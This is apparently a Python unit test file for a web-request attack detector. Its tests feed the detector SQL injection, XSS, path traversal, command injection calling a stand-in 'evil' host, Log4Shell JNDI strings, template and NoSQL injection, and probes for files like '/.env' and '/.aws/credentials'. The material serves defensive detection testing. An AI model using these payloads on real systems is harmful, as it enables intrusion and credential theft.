"""A bare quote is not an attack — the fix for the false-positive payload marker.

The old marker matched a lone apostrophe, so a search for "O'Brien" read as an
injection payload. The detector URL-decodes a path before matching, so these tests
go through that real path (not the raw regex): an ordinary quoted name is clean,
while a real break-out into SQL still fires — even when URL-encoded.
"""
import unittest

from mirage.answers import Answer
from mirage.detector import _injection_signals, _payload_classes, _recon_signals, classify
from mirage.fingerprint import Request


def carries_payload(path: str) -> bool:
    requests = [Request(path, 200, 0.0), Request(path, 200, 1.0)]
    signal = next(s for s in _injection_signals(requests) if s.name == "injection_payloads")
    return signal.strength > 0.0


class PayloadMarkerTest(unittest.TestCase):
    def test_bare_quote_in_a_name_is_not_a_payload(self):
        for benign in ("/search?q=O'Brien", "/users?name=d'Artagnan", "/q=it%27s%20fine"):
            self.assertFalse(carries_payload(benign), benign)

    def test_real_sql_injection_still_matches(self):
        for payload in ("/login?u=' OR 1=1--", "/x?id=1'%20union%20select%20pw",
                        "/a?q=admin'--", "/i?id=1' or '1'='1"):
            self.assertTrue(carries_payload(payload), payload)

    def test_traversal_and_xss_still_match(self):
        for payload in ("/..%2f..%2fetc/passwd", "/p?x=<script>alert(1)</script>"):
            self.assertTrue(carries_payload(payload), payload)


class HardenedCoverageTest(unittest.TestCase):
    def test_xss_beyond_script_tag(self):
        for payload in ("/s?q=<img src=x onerror=alert(1)>", "/s?q=<svg onload=alert(1)>",
                        "/go?u=javascript:alert(1)", "/s?q=<iframe src=//evil>"):
            self.assertTrue(carries_payload(payload), payload)

    def test_command_injection(self):
        for payload in ("/r?c=;wget http://evil/x", "/r?x=$(whoami)", "/r?x=`id`",
                        "/r?c=1||ping evil"):
            self.assertTrue(carries_payload(payload), payload)

    def test_more_sql_injection(self):
        for payload in ("/p?id=1;waitfor delay '0:0:5'", "/p?id=1 AND sleep(5)",
                        "/p?id=1 UNION ALL SELECT 1,2", "/p?q=' or 1=1 from information_schema"):
            self.assertTrue(carries_payload(payload), payload)

    def test_double_encoding_is_decoded(self):
        self.assertTrue(carries_payload("/i?id=1'%2520union%2520select%2520pw"))

    def test_windows_traversal(self):
        self.assertTrue(carries_payload("/f?p=..%2f..%2fwindows%2fwin.ini"))

    def test_innocent_urls_stay_clean(self):
        for benign in ("/blog/c++-tips", "/calc?x=3&y=2", "/filter?price=10&sort=asc",
                       "/p?x=1;id=2", "/api/orders?page=2", "/cart?add=42"):
            self.assertFalse(carries_payload(benign), benign)

    def test_evidence_names_the_classes(self):
        signal = next(s for s in _injection_signals([Request("/s?q=<script>", 200, 0.0)])
                      if s.name == "injection_payloads")
        self.assertIn("XSS", signal.evidence)

    def test_an_xss_only_session_is_flagged_as_injection(self):
        requests = [Request(f"/s?q=<img src=x onerror=alert({i})>", 200, float(i) * 0.5)
                    for i in range(8)]
        verdict = classify(requests)
        self.assertTrue(verdict.is_attacker)
        self.assertEqual(verdict.mode, "injection")


class EvasionAndModernClassesTest(unittest.TestCase):
    def test_plus_as_space_evasion_does_not_hide_sql_or_commands(self):
        """A query-string '+' is the space it encodes — the browser-default evasion."""
        for payload in ("/items?id=1'+OR+1=1--", "/x?id=1+union+select+pw+from+users",
                        "/ping?host=127.0.0.1;+wget+http://evil/x"):
            self.assertTrue(carries_payload(payload), payload)

    def test_log4shell(self):
        for payload in ("/s?q=${jndi:ldap://evil/a}", "/s?q=${jndi:dns://evil/a}",
                        "/s?q=${${lower:j}ndi:ldap://evil}"):
            self.assertTrue(carries_payload(payload), payload)

    def test_server_side_template_injection(self):
        for payload in ("/p?name={{7*7}}", "/p?name=${7*7}", "/p?name=%23{7*7}",
                        "/p?x=<%= 7*7 %>", "/p?x={{config.items()}}"):
            self.assertTrue(carries_payload(payload), payload)

    def test_nosql_injection(self):
        for payload in ("/login?user[$ne]=&pass[$ne]=", "/api?filter=$where:'1==1'",
                        '/api?q={"$ne":1}', "/u?id[$gt]="):
            self.assertTrue(carries_payload(payload), payload)

    def test_evidence_names_a_modern_class(self):
        signal = next(s for s in _injection_signals([Request("/s?q=${jndi:ldap://x}", 200, 0.0)])
                      if s.name == "injection_payloads")
        self.assertIn("log4shell", signal.evidence)

    def test_modern_evasions_leave_ordinary_urls_clean(self):
        for benign in ("/docs/{{placeholder}}", "/t?s=a+b+c", "/products?q=green+tea&sort=price",
                       "/blog/c++-tips", "/search?q=how+to+bake+bread"):
            self.assertFalse(carries_payload(benign), benign)


STOCK_PAGE = 75_055     # what Juice Shop answers any unknown path with


def session(*answers, pace: float = 0.05) -> list[Request]:
    """(path, size) pairs answered 200; a size of None is a log that carries none."""
    return [Request(path, 200, index * pace, answer=None if size is None else Answer(size, 1.0))
            for index, (path, size) in enumerate(answers)]


class StockPageTest(unittest.TestCase):
    """Apps that answer an unknown path with 200 and a stock page hide path guessing."""

    PROBES = ("/admin", "/.env", "/.git/config", "/backup.zip", "/.aws/credentials", "/wp-admin",
              "/server-status", "/phpmyadmin", "/.DS_Store")

    def guessing(self, requests) -> float:
        return next(s.strength for s in _recon_signals(requests) if s.name == "path_guessing")

    def test_recon_behind_a_stock_page_is_flagged(self):
        verdict = classify(session(*((path, STOCK_PAGE) for path in self.PROBES)))
        self.assertTrue(verdict.is_attacker)
        self.assertEqual(verdict.mode, "recon")
        self.assertTrue(any("stock page" in line for line in verdict.evidence))

    def test_without_sizes_the_verdict_is_what_it_was(self):
        verdict = classify(session(*((path, None) for path in self.PROBES)))
        self.assertFalse(verdict.is_attacker)
        self.assertFalse(any("stock page" in line for line in verdict.evidence))

    def test_an_administrator_reloading_admin_pages_is_not_guessing(self):
        pages = [(f"/admin/{name}", STOCK_PAGE) for name in ("users", "orders", "config", "login", "secrets")]
        self.assertEqual(self.guessing(session(*pages, *pages, pace=3.0)), 0.0)

    def test_an_api_client_with_answers_of_one_size_is_not_guessing(self):
        self.assertEqual(self.guessing(session(*((f"/api/orders/{n}", 2) for n in range(30)))), 0.0)

    def test_one_odd_path_is_not_enough(self):
        self.assertEqual(self.guessing(session(("/admin", STOCK_PAGE), ("/.env", STOCK_PAGE))), 0.0)
        self.assertEqual(self.guessing(session(*[("/.env", STOCK_PAGE)] * 5, ("/admin", STOCK_PAGE))), 0.0)
        self.assertEqual(self.guessing(session(("/.env", STOCK_PAGE), ("/.env?a=1", STOCK_PAGE))), 0.0)

    def test_dot_paths_that_apps_do_serve_do_not_count(self):
        served = [("/.well-known/security.txt", 40), ("/.well-known/assetlinks.json", 40),
                  ("/.netlify/functions/a", 40), ("/.netlify/functions/b", 40), ("/api/config", 40)]
        self.assertEqual(self.guessing(session(*served)), 0.0)

    def test_a_file_that_is_really_there_is_not_missing(self):
        requests = session(("/.env", 312), ("/.git/config", STOCK_PAGE), ("/backup.zip", STOCK_PAGE), ("/admin", 900))
        self.assertEqual(self.guessing(requests), 0.5)

    def test_ordinary_pages_of_the_same_app_stay_ordinary(self):
        requests = session(("/.env", STOCK_PAGE), ("/backup.zip", STOCK_PAGE), ("/", STOCK_PAGE), ("/about", STOCK_PAGE))
        self.assertEqual(self.guessing(requests), 0.5)

    def test_an_encoded_probe_is_recognised(self):
        self.assertEqual(self.guessing(session(("/%2eenv", STOCK_PAGE), ("/%252egit/config", STOCK_PAGE))), 1.0)


class ListOfLeftoversTest(unittest.TestCase):
    """Ordinary pages in between must not hide that someone works through a list."""

    def mixed(self, guesses: list[str], pages_between: int) -> list[Request]:
        requests, at = [], 0.0
        for guess in guesses:
            for path, status in ((guess, 404), *((f"/page/{number}", 200) for number in range(pages_between))):
                requests.append(Request(path, status, at))
                at += 0.1
        return requests

    def test_it_cannot_be_watered_down(self):
        guesses = [f"/{word}{ending}" for word in ("site", "users", "db", "old", "www") for ending in (".bak", ".sql", ".old", ".zip")]
        for between in (0, 1, 5, 20):
            verdict = classify(self.mixed(guesses, between))
            self.assertGreaterEqual(verdict.score, 0.8, between)
        self.assertIn("different leftover files", verdict.signals[0].evidence)

    def test_dead_links_do_not_add_up(self):
        for dead in ([f"/blog/2019/post-{number}" for number in range(60)], [f"/api/users/{number}" for number in range(60)],
                     [f"/img/{number}.png" for number in range(60)]):
            self.assertFalse(classify(self.mixed(dead, 5)).is_attacker, dead[0])

    def test_asking_for_one_file_again_and_again_is_not_a_list(self):
        self.assertFalse(classify(self.mixed(["/site.bak"] * 40, 5)).is_attacker)

    def test_a_file_that_is_there_does_not_count(self):
        requests = [Request(f"/exports/{number}.sql", 200, number * 5.0) for number in range(40)]
        self.assertFalse(classify(requests).is_attacker)


if __name__ == "__main__":
    unittest.main()
